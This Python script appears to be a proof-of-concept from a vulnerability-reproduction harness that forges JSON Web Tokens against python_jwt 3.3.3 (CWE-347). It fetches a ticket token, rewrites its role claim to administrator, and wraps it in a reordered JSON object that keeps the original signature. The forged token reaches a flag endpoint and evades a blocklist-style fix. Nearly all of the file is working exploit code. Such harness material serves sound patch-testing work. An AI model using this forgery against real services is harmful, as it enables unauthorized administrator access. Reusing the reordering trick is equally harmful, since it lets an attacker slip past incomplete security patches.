"""Variant (class: python_jwt token forgery, CWE-347) - defeats a payload-shape blocklist.

Same chain as the PoC, but the forged token's JSON object lists its ``signature``, ``payload`` and
``protected`` members in a different order. ``python_jwt==3.3.3`` / jwcrypto parse the object with
``json.loads`` (order-independent), so the forgery still verifies and still escalates to
administrator. It defeats the bad-fix control, which blocklists the exact byte sequence of the
canonical forgery (``"","protected"``) while leaving the vulnerable library in place: this reordered
object does not contain that sequence, so it slips through and reaches the flag. Only replacing the
vulnerable ``python_jwt`` (the reference fix) rejects every forgery shape.

Contract: as ``poc_target.py`` (argv[1] = edge URL; ARES_RUN_FLAG = fresh flag; verdict is the last
stdout line + exit code; the flag is never printed).
"""
import base64
import json
import os
import socket
import sys
import urllib.parse

flag = os.environ["ARES_RUN_FLAG"]
parts = urllib.parse.urlsplit(sys.argv[1])
HOST = parts.hostname or "127.0.0.1"
PORT = parts.port or 80

TICKET_TARGET = "/api/v1/get_ticket#"


def b64url_decode(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def b64url_encode(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def raw_http(target: str, headers=None) -> str:
    lines = [f"GET {target} HTTP/1.1", f"Host: {HOST}:{PORT}", "Connection: close"]
    lines += [f"{k}: {v}" for k, v in (headers or {}).items()]
    req = ("\r\n".join(lines) + "\r\n\r\n").encode()
    with socket.create_connection((HOST, PORT), timeout=20) as s:
        s.sendall(req)
        buf = b""
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            buf += chunk
    text = buf.decode("utf-8", "replace")
    return text.split("\r\n\r\n", 1)[1] if "\r\n\r\n" in text else text


def forge_admin_reordered(token: str) -> str:
    """Reforge to administrator with the JSON members in signature/payload/protected order."""
    header, payload, signature = token.split(".")
    claims = json.loads(b64url_decode(payload))
    claims["role"] = "administrator"
    fake = b64url_encode(json.dumps(claims, separators=(",", ":")).encode())
    return ('{" ' + header + "." + fake + '.":"","signature":"' + signature
            + '","payload":"' + payload + '","protected":"' + header + '"}')


try:
    body = raw_http(TICKET_TARGET)
    token = next(v for v in json.loads(body[body.index("{"):body.rindex("}") + 1]).values() if v)
    admin = forge_admin_reordered(token)
    flag_body = raw_http("/api/v1/flag", {"Authorization": admin})
except (OSError, socket.timeout):
    print("inconclusive")
    sys.exit(2)
except Exception:  # noqa: BLE001
    print("not_reproduced")
    sys.exit(1)

if flag in flag_body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
